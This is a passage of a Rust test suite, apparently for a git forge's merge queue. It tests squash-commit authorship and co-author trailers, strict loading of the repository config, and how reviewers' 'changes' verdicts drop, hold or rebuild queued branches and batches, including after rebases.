        let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
        assert!(!msg.contains("Co-authored-by: dependabot[bot]"), "the author bot is not a co-author too: {msg}");
        let who = squash_branch("agent/bot-person", &[bot, ("Bob Person", "bob@example.com", "person commit")]);
        assert_eq!(who, "Alex Stapleton|alex@example.com|Alex Stapleton|alex@example.com", "bot with a person: configured author and committer");
        let head = git::resolve(&f.bare, "refs/heads/agent/bot-person").unwrap().unwrap();
        let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
        let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
        assert!(msg.contains("Co-authored-by: dependabot[bot] <49699333+dependabot[bot]@users.noreply.github.com>"), "a bot beside another writer is a co-author, not a model/tool: {msg}");
        assert!(msg.contains("Co-authored-by: Bob Person <bob@example.com>"), "{msg}");
        let who = squash_branch("agent/not-bots", &[("dev-bot", "dev-bot@agents.invalid", "agent one"), ("abbot", "abbot@example.com", "abbot commit")]);
        assert_eq!(who, "Alex Stapleton|alex@example.com|Alex Stapleton|alex@example.com", "agents and people with bot in their name are not bots");
        let head = git::resolve(&f.bare, "refs/heads/agent/not-bots").unwrap().unwrap();
        let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
        let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
        assert!(msg.contains("Co-authored-by: dev-bot <dev-bot@agents.invalid>") && msg.contains("Co-authored-by: abbot <abbot@example.com>"), "{msg}");
    }

    #[test]
    fn without_or_with_an_invalid_commit_author_the_squash_stays_as_it_was() {
        for setting in ["", "commit_author = \"not an identity\"\n"] {
            let f = crate::testfx::fx();
            if !setting.is_empty() {
                f.commit_file("main", Some("main"), crate::repoconf::PATH, setting);
            }
            let _ = commit_as_author(&f, "agent/old", Some("main"), "a", "First.\n\nCo-authored-by: Claude <noreply@anthropic.com>\n", "Ada", "ada@example.invalid", "first\n\nFirst.\n\nCo-authored-by: Claude <noreply@anthropic.com>");
            let head = commit_as_author(&f, "agent/old", None, "b", "Second.\n", "Bob", "bob@example.invalid", "second\n\nSecond.");
            {
                let c = crate::store::open(&f.forge.root.dir).unwrap();
                crate::store::set_branch_caller(&c, "r", "refs/heads/agent/old", "pusher", "spiffe://t/z/wicket-dev/a/dev-pusher", None, false).unwrap();
            }
            f.queue("agent/old");
            step(&f.forge).unwrap();
            let cand = f.entry("agent/old").sha.unwrap();
            assert_ne!(cand, head);
            assert_eq!(bare_git(&f, &["log", "-1", "--format=%an|%ae|%cn|%ce", &cand]), "Ada|ada@example.invalid|microforge|mf@localhost", "{setting:?}");
            let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
            assert!(msg.contains("Co-authored-by: Bob <bob@example.invalid>"), "{msg}");
            assert!(!msg.contains("dev-pusher"), "no pusher co-author without the setting: {msg}");
            assert!(msg.contains("Claude <noreply@anthropic.com>") || msg.contains("claude"), "old message handling left as it was: {msg}");
        }
    }


    #[test]
    fn an_unknown_key_in_mains_config_leaves_the_reviewers_in_force() {
        let f = crate::testfx::fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\nsome_future_key = true\n");
        let strict = format!("{:#}", crate::repoconf::RepoConfig::load(&f.bare).unwrap_err());
        assert!(strict.contains("some_future_key"), "load stays strict and names the key: {strict}");
        assert_eq!(crate::repoconf::RepoConfig::load_or_default(&f.bare).reviewers, ["rev1"]);
    }

    #[test]
    fn a_renewal_is_refused_when_mains_config_has_an_unknown_key_and_names_it() {
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let old = f.commit("agent/b", Some("main"), "b");
        f.note_on(&old, "refs/heads/agent/b", "pass", 1, "2999-01-01T00:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap();
        let fix = f.commit_file("agent/b", Some("agent/b"), "b-fix.txt", "fixed\n");
        f.forge.review_with_queue(&rev1(), "r", "agent/b", "approve", None, true).unwrap();
        f.note_on(&fix, "refs/heads/agent/b", "pass", 2, "2999-01-01T00:00:00Z");
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewrs = [\"rev1\"]\n");
        let err = format!("{:#}", add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap_err());
        assert!(err.contains("can't be read") && err.contains("reviewrs"), "{err}");

    }
/// A repo whose main names `rev1` as a reviewer; a branch queued and approved on its head.
fn reviewer_fixture() -> crate::testfx::Fx {
    let f = fx();
    f.commit_file(
        "main",
        Some("main"),
        crate::repoconf::PATH,
        "reviewers = [\"rev1\"]\n",
    );
    f
}

/// A branch with a green own CI, approved by `rev1`, and queued; its head.
fn queued_approved(f: &crate::testfx::Fx, branch: &str, file: &str) -> String {
    let head = f.commit(branch, Some("main"), file);
    f.note_on(
        &head,
        &format!("refs/heads/{branch}"),
        "pass",
        1,
        "2999-01-01T00:00:00Z",
    );
    f.forge
        .review_with_queue(&rev1(), "r", branch, "approve", None, true)
        .unwrap();
    f.queue(branch);
    head
}

fn pass_job() -> serde_json::Value {
    serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": "pass", "summary": "exit 0" }])
}

/// The notice fixture with a configured reviewer `rev1` linked to wicket.
fn changes_notice_fixture(
    branch: &str,
) -> (
    crate::testfx::Fx,
    std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>,
) {
    let (f, got) = notice_fixture(branch);
    f.commit_file(
        "main",
        Some("main"),
        crate::repoconf::PATH,
        "reviewers = [\"rev1\"]\n",
    );
    let c = crate::store::open(&f.forge.root.dir).unwrap();
    crate::store::identity_set(
        &c,
        "rev1",
        crate::wake::WICKET,
        "spiffe://t/z/wicket-review/a/rev1",
    )
    .unwrap();
    (f, got)
}

#[test]
fn changes_after_queueing_before_its_run_drops_the_entry_and_tells_once() {
    // mf-bi3l: an approval taken back on the queued head before its run starts stops it before
    // merging; the owner and the reviewer are told once, and no run is wasted on it.
    let branch = "agent/mf-bi-a";
    let (f, got) = changes_notice_fixture(branch);
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let head = f.commit(branch, Some("main"), "bi-a");
    f.note_on(
        &head,
        &format!("refs/heads/{branch}"),
        "pass",
        1,
        "2999-01-01T00:00:00Z",
    );
    f.forge
        .request_review(&dev1(), "r", branch, None, None)
        .unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", branch, "approve", None, true)
        .unwrap();
    f.queue(branch);
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            branch,
            "changes",
            Some("please change the cache key".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(
        e.why.contains("rev1") && e.why.contains("changes") && e.why.contains("cache key"),
        "{}",
        e.why
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(main.as_str()),
        "main did not move"
    );
    assert_eq!(
        f.spooled(&head),
        0,
        "no run was started for a branch whose review was withdrawn"
    );
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    let drops: Vec<serde_json::Value> = loop {
        let d: Vec<serde_json::Value> = got
            .lock()
            .unwrap()
            .iter()
            .filter(|m| m["body"]["kind"] == "queue_dropped")
            .cloned()
            .collect();
        if d.len() >= 3 {
            break d;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "not three queue_dropped messages: {:?}",
            got.lock().unwrap()
        );
        std::thread::sleep(Duration::from_millis(50));
    };
    let mut told: Vec<(String, String)> = drops
        .iter()
        .map(|m| {
            (
                m["to"].as_str().unwrap_or("").to_string(),
                m["body"]["you"].as_str().unwrap_or("").to_string(),
            )
        })
        .collect();
    told.sort();
    assert_eq!(
        told,
        vec![
            (
                "spiffe://t/z/wicket-dev/a/dev1".to_string(),
                "owner".to_string()
            ),
            (
                "spiffe://t/z/wicket-review/a/rev1".to_string(),
                "reviewer".to_string()
            ),
            (
                "spiffe://t/z/wicket-review/a/reviewer".to_string(),
                "queuer".to_string()
            ),
        ],
        "{:?}",
        got.lock().unwrap()
    );
    step(&f.forge).unwrap();
    std::thread::sleep(Duration::from_millis(300));
    let count = got
        .lock()
        .unwrap()
        .iter()
        .filter(|m| m["body"]["kind"] == "queue_dropped")
        .count();
    assert_eq!(count, 3, "the notice goes out once");
}

#[test]
fn changes_while_the_batch_runs_drops_the_entry_before_it_can_merge() {
    // mf-bi3l: a changes verdict on the queued head while its candidate's run is going stops it.
    let branch = "agent/mf-bi-run";
    let f = reviewer_fixture();
    let head = queued_approved(&f, branch, "bi-run");
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    assert_eq!(cand, head, "its own commit on main is its candidate");
    candidate_note(
        &f,
        &cand,
        "running",
        8,
        serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": "running" }]),
    );
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            branch,
            "changes",
            Some("not ready".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(
        e.why.contains("rev1") && e.why.contains("changes"),
        "{}",
        e.why
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(main.as_str()),
        "main did not move"
    );
    assert_eq!(f.spooled(&head), 0, "the drop started no new run");
}

#[test]
fn changes_after_the_batch_passed_but_before_the_merge_step_drop_the_entry() {
    // mf-bi3l: the check is at the last moment, not only when the candidate was built.
    let branch = "agent/mf-bi-pass";
    let f = reviewer_fixture();
    let head = queued_approved(&f, branch, "bi-pass");
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    assert_eq!(cand, head);
    candidate_note(&f, &cand, "pass", 9, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            branch,
            "changes",
            Some("found a bug".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(
        e.why.contains("rev1") && e.why.contains("changes") && e.why.contains("found a bug"),
        "{}",
        e.why
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(main.as_str()),
        "main did not move"
    );
}

#[test]
fn the_middle_of_a_batch_that_loses_its_approval_is_dropped_front_merges_and_the_top_is_rebuilt_without_it()
 {
    // mf-bi3l: front merges on the pass covering it, middle drops for changes, top gets a new
    // candidate without middle; the changes drop is neither bad batch verdict nor a drop weight.
    let f = reviewer_fixture();
    let names = ["agent/mf-bi-1-a", "agent/mf-bi-2-b", "agent/mf-bi-3-c"];
    let heads: Vec<String> = names
        .iter()
        .enumerate()
        .map(|(k, b)| queued_approved(&f, b, &format!("bi-{k}.txt")))
        .collect();
    step(&f.forge).unwrap();
    let a_cand = f.entry(names[0]).sha.unwrap();
    let c_cand = f.entry(names[2]).sha.unwrap();
    assert_eq!(a_cand, heads[0]);
    candidate_note(&f, &c_cand, "pass", 20, pass_job());
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            names[1],
            "changes",
            Some("middle needs work".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    assert_eq!(f.entry(names[0]).state, "merged", "{:?}", f.entry(names[0]));
    assert_eq!(
        f.entry(names[1]).state,
        "dropped",
        "{:?}",
        f.entry(names[1])
    );
    assert!(
        f.entry(names[1]).why.contains("changes"),
        "{}",
        f.entry(names[1]).why
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(a_cand.as_str()),
        "front merged on its covering pass"
    );
    let top = f.entry(names[2]);
    assert!(
        top.open() && top.state == "rebased",
        "top stays queued for a new candidate: {top:?}"
    );
    assert_ne!(
        top.sha.as_deref(),
        Some(c_cand.as_str()),
        "top's old candidate was tested on middle"
    );
    assert_eq!(
        top.base.as_deref(),
        Some(a_cand.as_str()),
        "top rebuilt without middle, on the front's candidate: {top:?}"
    );
    let c_new = top.sha.unwrap();
    let tree = f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "ls-tree",
        "--name-only",
        &c_new,
    ]);
    assert!(
        tree.contains("bi-0.txt") && tree.contains("bi-2.txt") && !tree.contains("bi-1.txt"),
        "{tree}"
    );
    candidate_note(&f, &c_new, "pass", 21, pass_job());
    for _ in 0..3 {
        step(&f.forge).unwrap();
        if f.entry(names[2]).state == "merged" {
            break;
        }
    }
    assert_eq!(f.entry(names[2]).state, "merged", "{:?}", f.entry(names[2]));
    let main_files = f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "ls-tree",
        "--name-only",
        "main",
    ]);
    assert!(
        main_files.contains("bi-0.txt")
            && main_files.contains("bi-2.txt")
            && !main_files.contains("bi-1.txt"),
        "{main_files}"
    );
    let d = 29.0 / 30.0;
    let s = load_batch_size(&f.forge, "r").unwrap();
    close(s.seen, (20.0 * d + 1.0) * d + 1.0);
    close(s.bad, 2.0 * d * d);
    let weights: i64 = db(&f.forge)
        .unwrap()
        .query_row(
            "SELECT COUNT(*) FROM queue_drop_weight WHERE repo = 'r' AND head = ?1",
            [&heads[1]],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(weights, 0, "the changes drop raised no drop weight");
}

#[test]
fn a_new_approval_after_changes_on_the_same_head_makes_it_mergeable_again() {
    // mf-bi3l: changes stops the entry; a later approval of the same head clears it by base::approved.
    let branch = "agent/mf-bi-redo";
    let f = reviewer_fixture();
    let head = queued_approved(&f, branch, "bi-redo");
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    assert_eq!(cand, head);
    candidate_note(&f, &cand, "pass", 30, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            branch,
            "changes",
            Some("not yet".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    assert_eq!(
        f.entry(branch).state,
        "dropped",
        "changes dropped the entry"
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(main.as_str())
    );
    f.forge
        .review_with_queue(&rev1(), "r", branch, "approve", None, true)
        .unwrap();
    f.queue(branch);
    for _ in 0..3 {
        step(&f.forge).unwrap();
        if f.entry(branch).state == "merged" {
            break;
        }
    }
    let e = f.entry(branch);
    assert_eq!(
        e.state, "merged",
        "the new approval makes the same head mergeable again: {e:?}"
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(head.as_str())
    );
}

#[test]
fn only_a_counting_verdict_stops_a_queued_branch_and_an_owner_counts() {
    // mf-bi3l: a developer's changes changes nothing; a repo reviewer's or an owner's does.
    let f = reviewer_fixture();
    let a = "agent/mf-bi-rev";
    let head_a = queued_approved(&f, a, "bi-rev");
    step(&f.forge).unwrap();
    candidate_note(&f, &head_a, "pass", 40, pass_job());
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            a,
            "changes",
            Some("reviewer says no".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    assert_eq!(f.entry(a).state, "dropped", "{:?}", f.entry(a));

    let b = "agent/mf-bi-dev";
    let head_b = queued_approved(&f, b, "bi-dev");
    step(&f.forge).unwrap();
    let cand_b = f.entry(b).sha.unwrap();
    candidate_note(&f, &cand_b, "pass", 41, pass_job());
    f.forge
        .review_with_queue(
            &dev1(),
            "r",
            b,
            "changes",
            Some("developer objects".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    assert_eq!(
        f.entry(b).state,
        "merged",
        "a developer's changes does not count: {:?}",
        f.entry(b)
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(head_b.as_str())
    );

    let c = "agent/mf-bi-owner";
    let _head_c = queued_approved(&f, c, "bi-owner");
    step(&f.forge).unwrap();
    let cand_c = f.entry(c).sha.unwrap();
    candidate_note(&f, &cand_c, "pass", 42, pass_job());
    f.forge
        .review_with_queue(
            &f.owner,
            "r",
            c,
            "changes",
            Some("owner says no".into()),
            true,
        )
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(c);
    assert_eq!(e.state, "dropped", "an owner's changes counts: {e:?}");
    assert!(
        e.why.contains("owner") && e.why.contains("changes"),
        "{}",
        e.why
    );
}

#[test]
fn unreadable_reviews_hold_the_entry_and_the_next_step_tries_again() {
    // mf-bi3l: nothing merges on a guess; an entry whose reviews can't be read waits, not dropped.
    let branch = "agent/mf-bi-unread";
    let f = reviewer_fixture();
    let head = queued_approved(&f, branch, "bi-unread");
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    assert_eq!(cand, head);
    candidate_note(&f, &cand, "pass", 50, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let marker = f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "rev-parse",
        crate::review::MIGRATED,
    ]);
    f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "update-ref",
        "-d",
        crate::review::MIGRATED,
    ]);
    f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "notes",
        "--ref=refs/notes/review",
        "add",
        "-f",
        "-m",
        "not json",
        &head,
    ]);
    for _ in 0..2 {
        step(&f.forge).unwrap();
        let e = f.entry(branch);
        assert!(
            e.open() && e.state == "rebased",
            "the entry waits, not dropped: {e:?}"
        );
        assert!(
            e.why.contains("reviews")
                && (e.why.contains("can't be read") || e.why.contains("read")),
            "{}",
            e.why
        );
        assert_eq!(
            git::resolve(&f.bare, MAIN).unwrap().as_deref(),
            Some(main.as_str()),
            "main did not move on a guess"
        );
    }
    f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "update-ref",
        crate::review::MIGRATED,
        &marker,
    ]);
    for _ in 0..3 {
        step(&f.forge).unwrap();
        if f.entry(branch).state == "merged" {
            break;
        }
    }
    assert_eq!(
        f.entry(branch).state,
        "merged",
        "once readable, the next step tries again: {:?}",
        f.entry(branch)
    );
    assert_eq!(
        git::resolve(&f.bare, MAIN).unwrap().as_deref(),
        Some(head.as_str())
    );
}

#[test]
fn an_approval_after_changes_before_the_merge_clears_it_and_another_reviewers_approval_does_not() {
    // mf-bi3l: base::approved's rule: the same reviewer's later approval clears its changes; another
    // reviewer's approval leaves the first reviewer's changes standing.
    let f = fx();
    f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\", \"rev2\"]\n");
    let a = "agent/mf-bi-clear";
    let head_a = queued_approved(&f, a, "bi-clear");
    step(&f.forge).unwrap();
    candidate_note(&f, &head_a, "pass", 60, pass_job());
    f.forge.review_with_queue(&rev1(), "r", a, "changes", Some("fix it".into()), true).unwrap();
    f.forge.review_with_queue(&rev1(), "r", a, "approve", None, true).unwrap();
    step(&f.forge).unwrap();
    assert_eq!(f.entry(a).state, "merged", "same reviewer's approval clears it: {:?}", f.entry(a));
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(head_a.as_str()));

    let b = "agent/mf-bi-both";
    let head_b = queued_approved(&f, b, "bi-both");
    step(&f.forge).unwrap();
    let cand_b = f.entry(b).sha.unwrap();
    candidate_note(&f, &cand_b, "pass", 61, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    f.forge.review_with_queue(&rev1(), "r", b, "changes", Some("still wrong".into()), true).unwrap();
    f.forge.review_with_queue(&rev2, "r", b, "approve", None, true).unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(b);
    assert_eq!(e.state, "dropped", "another reviewer's approval does not outweigh changes: {e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("still wrong"), "{}", e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
    let _ = head_b;
}

#[test]
fn an_owner_queued_branch_without_approval_merges_as_before_even_with_older_changes() {
    // mf-bi3l: queueing without any approval stays valid; only changes after it was queued stop it.
    let branch = "agent/mf-bi-owner-queue";
    let f = reviewer_fixture();
    let head = f.commit(branch, Some("main"), "bi-owner-queue");
    f.note_on(&head, &format!("refs/heads/{branch}"), "pass", 70, "2999-01-01T00:00:00Z");
    f.forge.review_with_queue(&rev1(), "r", branch, "changes", Some("old objection".into()), true).unwrap();
    f.queue(branch);
    for _ in 0..3 {
        step(&f.forge).unwrap();
        if f.entry(branch).state == "merged" {
            break;
        }
    }
    assert_eq!(f.entry(branch).state, "merged", "an old changes before queueing does not stop an owner-queued branch: {:?}", f.entry(branch));
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(head.as_str()));
}

#[test]
fn changes_to_the_middle_while_the_batch_runs_drop_it_and_rebuild_the_rest() {
    // mf-bi3l: a middle branch losing its approval while the batch runs is dropped; the branches
    // behind it get a new candidate without it, and front merges if its own candidate passed.
    let f = reviewer_fixture();
    let names = ["agent/mf-bi-run-1-a", "agent/mf-bi-run-2-b", "agent/mf-bi-run-3-c"];
    let heads: Vec<String> = names.iter().enumerate().map(|(k, b)| queued_approved(&f, b, &format!("run-{k}.txt"))).collect();
    step(&f.forge).unwrap();
    let a_cand = f.entry(names[0]).sha.unwrap();
    let c_old = f.entry(names[2]).sha.unwrap();
    assert_eq!(a_cand, heads[0]);
    candidate_note(&f, &c_old, "running", 80, serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": "running" }]));
    f.forge.review_with_queue(&rev1(), "r", names[1], "changes", Some("middle broke".into()), true).unwrap();
    step(&f.forge).unwrap();
    assert_eq!(f.entry(names[0]).state, "merged", "{:?}", f.entry(names[0]));
    assert_eq!(f.entry(names[1]).state, "dropped", "{:?}", f.entry(names[1]));
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(a_cand.as_str()));
    let top = f.entry(names[2]);
    assert!(top.open() && top.state == "rebased", "{top:?}");
    assert_ne!(top.sha.as_deref(), Some(c_old.as_str()), "top was rebuilt without the middle: {top:?}");
    assert_eq!(top.base.as_deref(), Some(a_cand.as_str()), "{top:?}");
    let c_new = top.sha.unwrap();
    let tree = f.git(&["--git-dir", f.bare.to_str().unwrap(), "ls-tree", "--name-only", &c_new]);
    assert!(tree.contains("run-0.txt") && tree.contains("run-2.txt") && !tree.contains("run-1.txt"), "{tree}");
    candidate_note(&f, &c_new, "pass", 81, pass_job());
    for _ in 0..3 {
        step(&f.forge).unwrap();
        if f.entry(names[2]).state == "merged" {
            break;
        }
    }
    assert_eq!(f.entry(names[2]).state, "merged", "{:?}", f.entry(names[2]));
}

fn two_reviewer_fixture() -> crate::testfx::Fx {
    let f = fx();
    f.commit_file(
        "main",
        Some("main"),
        crate::repoconf::PATH,
        "reviewers = [\"rev1\", \"rev2\"]\n",
    );
    f
}

fn rebase_onto_main(f: &crate::testfx::Fx, branch: &str) -> String {
    f.git(&["checkout", "-q", branch]);
    f.git(&["rebase", "-q", "main"]);
    f.publish(branch)
}

#[test]
fn changes_on_a_rebased_new_head_after_queueing_stops_the_entry() {
    // mf-bi3l review: accepting a same-patch moved head must not hide a changes verdict on the
    // new head that came after the entry was queued.
    let branch = "agent/mf-bi-moved-new";
    let f = reviewer_fixture();
    let h1 = queued_approved(&f, branch, "moved-new.txt");
    f.commit_file("main", Some("main"), "main-moved-new.txt", "moved\n");
    let h2 = rebase_onto_main(&f, branch);
    assert_ne!(h2, h1);
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("new head needs work".into()), true)
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("new head needs work"), "{}", e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
}

#[test]
fn changes_on_the_old_head_carry_to_a_same_patch_new_head_and_block_it() {
    // mf-bi3l review: a changes on H1 while queued carries to H2 (same patch) until that
    // reviewer approves H2; reading only H2's own reviews would lose it.
    let branch = "agent/mf-bi-moved-old";
    let f = reviewer_fixture();
    let h1 = queued_approved(&f, branch, "moved-old.txt");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("old head needs work".into()), true)
        .unwrap();
    f.commit_file("main", Some("main"), "main-moved-old.txt", "moved\n");
    let h2 = rebase_onto_main(&f, branch);
    assert_ne!(h2, h1);
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("old head needs work"), "{}", e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
}

#[test]
fn the_same_reviewers_approval_of_a_rebased_head_clears_its_old_heads_changes() {
    // mf-bi3l review: old-head changes carried by the same patch end when that reviewer
    // approves the new head.
    let branch = "agent/mf-bi-moved-cleared";
    let f = two_reviewer_fixture();
    queued_approved(&f, branch, "moved-cleared.txt");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("old no".into()), true)
        .unwrap();
    f.commit_file("main", Some("main"), "main-moved-cleared.txt", "moved\n");
    rebase_onto_main(&f, branch);
    f.forge
        .review_with_queue(&rev1(), "r", branch, "approve", None, true)
        .unwrap();
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    candidate_note(&f, &cand, "pass", 131, pass_job());
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "merged", "the same reviewer's approval clears it: {e:?}");
}

#[test]
fn another_reviewers_approval_of_a_rebased_head_leaves_the_old_heads_changes_standing() {
    // mf-bi3l review: a different reviewer's approval of H2 does not clear rev1's carried changes.
    let branch = "agent/mf-bi-moved-other";
    let f = two_reviewer_fixture();
    queued_approved(&f, branch, "moved-other.txt");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("rev1 says no".into()), true)
        .unwrap();
    f.commit_file("main", Some("main"), "main-moved-other.txt", "moved\n");
    rebase_onto_main(&f, branch);
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    f.forge
        .review_with_queue(&rev2, "r", branch, "approve", None, true)
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("rev1 says no"), "{}", e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
}

#[test]
fn changes_on_the_old_head_do_not_carry_to_a_trusted_push_with_a_different_patch() {
    // mf-bi3l review: a token that may merge pushing a different patch starts a new state; only
    // verdicts on the new head count, so H1's changes do not stop H2.
    let branch = "agent/mf-bi-trusted-newstate";
    let f = reviewer_fixture();
    queued_approved(&f, branch, "trusted-a.txt");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("old state no".into()), true)
        .unwrap();
    let h2 = f.commit_file(branch, None, "trusted-b.txt", "different patch\n");
    crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &format!("refs/heads/{branch}"), &h2).unwrap();
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    candidate_note(&f, &cand, "pass", 130, pass_job());
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "merged", "only H2's verdicts count in the new state: {e:?}");
}

#[test]
fn changes_on_a_trusted_push_with_a_different_patch_stops_the_entry() {
    // mf-bi3l review: accepting a trusted moved head must not hide a changes verdict on that
    // new head that came after queueing.
    let branch = "agent/mf-bi-trusted-changes";
    let f = reviewer_fixture();
    queued_approved(&f, branch, "trusted-c.txt");
    let h2 = f.commit_file(branch, None, "trusted-d.txt", "different patch\n");
    crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &format!("refs/heads/{branch}"), &h2).unwrap();
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("trusted new head no".into()), true)
        .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("trusted new head no"), "{}", e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
}

#[test]
fn a_blocked_middle_with_a_front_that_has_no_own_pass_merges_nothing_and_runs_the_front() {
    // mf-bi3l review: the top's pass contained the blocked middle, so the front without its own
    // pass cannot merge on it; nothing merges and the front gets a run of its own candidate.
    let f = reviewer_fixture();
    let a = "agent/mf-bi-nopass-a";
    let b = "agent/mf-bi-nopass-b";
    f.commit(a, Some("main"), "nopass-a1.txt");
    let a_head = f.commit_file(a, None, "nopass-a2.txt", "two\n");
    f.forge.review_with_queue(&rev1(), "r", a, "approve", None, true).unwrap();
    f.queue(a);
    queued_approved(&f, b, "nopass-b.txt");
    step(&f.forge).unwrap();
    let a_cand = f.entry(a).sha.unwrap();
    assert_ne!(a_cand, a_head, "a two-commit branch gets a squash candidate with no run yet");
    assert_eq!(f.spooled(&a_cand), 0, "only the top candidate ran initially");
    let b_cand = f.entry(b).sha.unwrap();
    candidate_note(&f, &b_cand, "pass", 101, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", b, "changes", Some("top cannot land either".into()), true)
        .unwrap();
    step(&f.forge).unwrap();
